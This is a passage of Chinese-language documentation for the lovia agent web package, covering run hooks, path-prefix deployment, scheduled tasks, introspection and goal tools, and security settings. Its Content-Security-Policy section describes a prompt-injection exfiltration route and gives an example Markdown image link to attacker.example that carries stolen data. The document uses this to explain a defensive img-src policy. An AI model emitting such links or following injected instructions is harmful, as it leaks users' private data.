续跑的每一段共用它。它在写入这次运行的任何数据之前执行，所以抛出 `HTTPException` 会拒绝这次运行，
且不留下任何痕迹：聊天消息会收到这个错误，不会新建对话，中断的运行仍可恢复；定时任务的这次触发
记为一次失败的运行，然后按计划等下一次。请让它尽快返回：每条消息都要等它返回后才开始运行。
`trigger` 包含：

| 字段 | 说明 |
| --- | --- |
| `client_context` | 页面提供的上下文（`provideContext` 的各个 key）：UI 状态。**它由浏览器控制，绝不要据此判断身份或权限。** 注意不是 `request.client`，后者是客户端的网络地址 |
| `request` | 发起这次运行的请求，`auth=` 已经执行过：身份在这里（`request.state`）。没有人发起的运行为 `None` |
| `source` | 运行的来源：`user`（一条消息，或重连时恢复的运行）、`schedule:<id>`、`subagent:<session>`（fork 的是 `subagent:<session>:fork`）、`subagent-report:<task>`、`subagent-message:<task>`（运行中任务的消息） |
| `resumed` | 是否是重连时从 checkpoint 恢复的运行 |
| `session_id`、`agent` | 所属对话，以及即将运行的 agent |

每次运行都有客户端上下文，包括没有人发起的那些：

- **重启后恢复。** checkpoint 不保存上下文，所以服务端把这次运行的 `client_context` 存在它的
  checkpoint 指针旁边，运行结束时清掉；恢复时取回它，`request` 是重连的那个请求。
- **定时任务。** 定时任务相当于一条延后发送的消息：在定时任务对话框里创建的，保存创建那一刻
  页面的上下文；agent 用 `schedule_run` 创建的，保存它所在运行的上下文。每次触发都用它，
  `request=None`。
- **子 agent 任务及其汇报**使用所属对话最近一次的上下文，`request=None`。

客户端上下文编码成 JSON 后上限 64 KB。不设置 `run_deps` 时，运行没有 deps（和 core 的
`Runner` 一样）；如果请求带了客户端上下文，服务端会记一条警告日志。

## 部署在路径前缀下

反向代理把应用发布在 `/lovia/` 下、转发前剥掉该前缀时，需要把前缀告诉 uvicorn：

```nginx
location /lovia/ {
    proxy_pass http://127.0.0.1:8000/;   # 末尾的斜杠会剥掉 /lovia
}
```

```python
serve(app, root_path="/lovia")           # 或：lovia web --root-path /lovia
```

页面从每个请求中取得前缀，因此静态资源、API 请求、事件流和 token cookie 都限定在该前缀下；
同一主机上的两个实例各自保存 token，互不覆盖。静态资源地址不含协议和主机名，终止 TLS 的
代理也不会让它们变成被拦截的 `http://` 请求。服务端本身仍在根路径响应，请通过代理打开页面。

如果要把 `create_app()` 应用放进已有的 FastAPI 应用，可以直接挂载
（见 [HTTP API](http-api.md#挂载-create_app-应用)），前缀的处理方式相同。

## 托管 Run 生命周期

聊天 Run（流式或阻塞式）都由服务端后台任务托管。SSE 连接断开后，Run 仍会继续执行，客户端
可以稍后重连；阻塞式 `/api/chat` 的客户端断开后，Run 同样会执行完毕并写入聊天。

- **用户取消**：把已完成 Turn 写入 Session，移除悬空 Tool 调用并清理 Checkpoint。
- **服务端关闭**：协作式取消 Run，但保留 Checkpoint，以便部署后重新连接并恢复。
- **容量**：由 `max_background_runs` 限制；满载时新请求返回 HTTP 429。
- **阻塞式 `/api/chat`**：等待 Run 结束并返回结果（[详见](http-api.md#阻塞式-turn)）。
  由于没有客户端可询问，需要审批的 Tool 调用交给 Agent 的 `approval_handler`，否则拒绝。

正在运行的 Run、审批状态和 SSE 订阅都保存在进程内，因此只能使用一个 Worker。SQLite 数据
可以跨重启保留，但持久化存储无法让这些进程内状态支持多 Worker。

## 定时任务

Web 包会持久化定时任务，支持三种触发方式：

| 触发器 | 值 |
| --- | --- |
| `at` | ISO-8601 时间戳或 Unix 时间戳 |
| `every` | 秒数间隔 |
| `cron` | 五段式 Cron 表达式，按服务器本地时间匹配；`lovia[web]` 已包含 `croniter` |

`Scheduling(store)` 提供需要审批的 `schedule_run` 工具。模型可以建议创建定时任务，
但只有用户批准工具调用后才会保存。`continue_session=True` 会把结果追加到同一对话；
如果该对话正有 Run 在执行，定时指令会直接注入当前 Run；删除该对话时，定时任务也会一并删除。设置
`continue_session=False` 后，每次触发都会创建新的 Session；如果上一次定时 Run 尚未结束，
本次触发会直接跳过，不会排队，并在任务的运行历史里留下一条 `skipped` 记录。这样新建的对话会链接回
它的定时任务（`origin.kind == "schedule"`，`origin.schedule_id`）。服务停机期间错过多个触发时刻时，
恢复后只补发一次。

定时任务可以有 `name`（工具也接受这个参数；没有名称时，界面显示指令的第一行）。通过 HTTP 创建的任务
可以指定新对话的工作位置：`workspace_root` 和 `workspace_mode`，校验规则与新建对话相同；
`schedule_run` 沿用发起调用的对话的设置。`POST /api/schedules/preview` 在保存前返回触发器接下来的
三次触发时间，以及服务器的 UTC 偏移，因为 cron 按服务器时钟匹配。

重复任务可以设置自然语言停止条件 `until`，例如“每分钟检查日志，直到出现 ready”。
每次运行完成任务后，模型都会收到检查该条件的指令；如果条件满足，它会调用
`cancel_schedule` 停用任务。这段检查指令只给模型看：对话界面、导出和 API 返回的消息里，只显示用户自己写的指令。使用 `until` 时还必须设置以下至少一项硬性上限，以免模型
没有识别出条件已经满足：

- `max_fires`：最多触发指定次数；
- `expires_at`：到期后不再触发。

插件还提供无需审批的 `list_schedules` 和 `cancel_schedule`。取消只会停用任务，不会删除记录。
停止条件通常由无人值守的定时运行自行处理，而这类运行中的
审批请求只会让运行暂停、直到有人回答，因此 `cancel_schedule` 不能依赖审批。

如果工作要立即开始、但放在单独的对话里，插件还提供 `start_session(instruction, title=None)`。
它新建一个顶层对话，立即用当前对话的 agent 执行 `instruction`，沿用发起调用的那次 Run 的上下文，
并返回 `{session_id, title, status}`。新对话会链接回发起它的对话（`origin.kind == "spawn"`），
但不归属于它：删除任一对话都不影响另一个，新对话的回答也不会回报给原对话。这个工具无需审批，
因为新对话立即可见，且受 `max_background_runs` 限制；达到上限时调用失败，不会留下空对话。

## 自省

`Introspection()` 给 agent 一组只读工具，用来回答关于它所在应用本身的问题，这样它不必去翻
lovia 的数据库：

| 工具 | 返回 |
| --- | --- |
| `list_workspaces()` | 页面上的工作区列表，带每个工作区的对话数（不含子任务和已归档的），并标出本对话所在的那个 |
| `list_chats(query="", workspace=None, archived=False, limit=20)` | 对话列表，置顶的在前，其余按最近活动排序：id、标题、工作区、最后活动时间。`workspace` 可以是路径，也可以是列表里的名称 |
| `read_chat(chat_id, last=20, skip=0)` | 一个对话里保存下来的用户和助手文字：不含工具调用和结果，去掉定时任务附加的停止检查；还没结束的一轮（正在运行、等待审批、因重启中断）读到它进行到的地方；单条和总量都有上限，`skip` 向前翻页 |
| `lovia_status()` | 版本；本对话的工作区、模式和模型；在 `default_app` 下还有已配置的模型和本对话的模型设置；有设置页 → MCP 时，还有每个服务器在本对话中的开关状态、任一对话或设置页测试最近一次连接的结果（从不包含服务器自己的报错文字），以及项目 `.mcp.json` 里没有启动的服务器和原因（等待用户确认、已关闭、无法使用） |

`lovia web` 的助手默认带着它（后台子 Agent 不带）。自己的应用用
`Agent(..., plugins=[Introspection()])` 加上即可；它从 Run 上读取所在的应用，所以不需要参数。
这些工具能看到应用存储里的所有对话：只在这些对话都属于同一个人时才加。

## 目标

页面上的 [`/goal`](web-ui.md#目标) 靠的是 `Goal()`：一个 `update_goal(objective, status)` 工具，
一个把目标读回来的 `get_goal()`，加一个[输出护栏](guardrails.md#把-run-送回去)。记下的目标还是
`active` 时，护栏把答案送回去
（`complete`、`blocked`、`cancelled` 都算了结）。

```python
from lovia.web import Goal

agent = Agent(name="coder", model="<model>", plugins=[Goal()],
              output_continue_limit=15)
```

- **它不保存状态。** 目标就是 transcript 里最新一次成功的 `update_goal` 调用，所以 Session 的历史
  在，它就在；对话的分支也带着它。
- **调大 `output_continue_limit`。** 默认每次 Run 只允许三轮；`lovia web` 给助手的是 15。轮次用完时
  答案算通过（这个护栏不会让 Run 失败），下一次 Run 仍然受目标约束。
- **只约束用户发起的 Run，也只有它能改目标**：最新一条指令的 origin 是 `user` 才算，`agent`
  （fork 的任务）和 `scheduler` 不算；这样的 Run 仍然可以读目标。报告（`subagent`、进程退出）
  不影响判断。
- **是否完成由模型判断。** 想用自己的裁判，或者靠运行什么来检查，就自己写护栏：
  [做到目标达成为止](guardrails.md#常见写法)。

`lovia web` 的助手默认带着它（后台子 Agent 不带）；Agent 带着它，页面就提供 `/goal`
（`AgentInfo.goal`）。

## 安全检查

- 个人使用时保持 `host="127.0.0.1"`。`serve()` 在非回环地址上从不匿名开放 API；
  请妥善保管 token，将其视同密码。
- 面向不可信用户时，应限制或关闭可写 Workspace。任何持有 token 的人都可以让 Agent
  修改文件或执行 Shell 命令。
- 设置 `suspend_after`，让无人处理的审批暂停运行，而不是长期占用容量。
- 只使用一个 Worker，并备份 SQLite 数据库。
- 多用户部署还需要 TLS、按用户认证（`auth=`）和限流。共享 token 只适合单用户场景。
- 审批卡片由正在聊天的人回答，所以面向别人提供服务时 `ask` 等于 `allow`：把工作区外的访问设成
  `deny`，密钥不要放在 agent 够得着的文件系统上（见[工作区](workspace.md#模式)）。
- 聊天页不设置 Content-Security-Policy，所以模板 block 和扩展脚本可以嵌入其他站点的 iframe。
  lovia 渲染的不可信内容（`html` 页面、文件面板的 HTML 预览）运行在自带防护的框架里：不透明源，
  也不能把自己导航到别处。你自己设置的页面策略（在反向代理或中间件里）会被这些 `srcdoc` 框架
  继承；页面依赖内联脚本，所以 `script-src` 必须允许内联；`frame-src` 不影响 `srcdoc` 框架。
  下文给出一个起步用的策略。

生产使用前请阅读完整的[生产部署](deployment.md)指南。

### Content-Security-Policy 示例

页面会渲染模型写的 Markdown，其中指向其他主机的图片在回复显示时就会被请求。如果模型读到了
不该外传的内容（网页或文件里的提示注入可以要求它这么做），它可以把这些数据放进图片 URL：
`![](https://attacker.example/?d=...)`，浏览器就会把它发出去。链接还需要用户点击，图片不需要。

能挡住这一点的最小策略是限制图片的来源。把它放在 `head` block 里：

```html+jinja
{% block head %}
<meta http-equiv="Content-Security-Policy" content="img-src 'self' data: blob:">
{% endblock %}
```

`data:` 是必需的：图表导出和样式表里的图标都用到它。lovia 自己的代码目前不显示 `blob:` 图片；
保留 `blob:` 是为了让扩展可以预览它手里的文件。`srcdoc` 框架会继承这条策略：`html` 页面本来就
只允许 `data:` 和 `blob:` 图片；文件面板的 HTML 预览里的图片现在也要过这条规则，用户依赖这个
预览的话请检查一下。

更严格的策略（带 `default-src`，写在同一个标签里，或由反向代理以响应头下发）必须继续允许页面
及其框架用到的东西：

```text
default-src 'self';
script-src 'self' 'unsafe-inline';
style-src 'self' 'unsafe-inline';
img-src 'self' data: blob:;
font-src 'self' data:;
media-src 'self' data: blob:;
connect-src 'self';
object-src 'self'
```

- 脚本的 `'unsafe-inline'`：页面顶部的主题脚本、包住每个不可信文档的框架里的转发脚本，以及
  `html` 页面自己的脚本。样式：这些框架里的 `<style>` 元素。
- `connect-src 'self'`：API 请求和 `/api/events` 事件流。
- `object-src 'self'`：PDF 预览是一个 `<embed>`。
- `font-src data:` 和 `media-src data: blob:`：`html` 页面自己的策略允许这些；不写的话，这类
  页面就用不了它们。
- Mermaid 和 ECharts 在首次使用时从应用的 `/static/` 加载，`'self'` 已经覆盖。不需要
  `'unsafe-eval'`。
- 加上 `ChatUI(scripts=, styles=)` 和模板 block 加载资源的来源。
- `frame-src` 不影响 `srcdoc` 框架；按你自己的 iframe 需要设置。

加上策略后看一下浏览器控制台里的 CSP 报错：你的扩展或视图可能还需要更多。

## 延伸阅读

- [Web UI](web-ui.md)：内置浏览器体验与 CLI
- [HTTP API](http-api.md)：端点、SSE 格式和 `ChatStore`
- [工具审批](tools.md#工具审批)：服务端审批流程
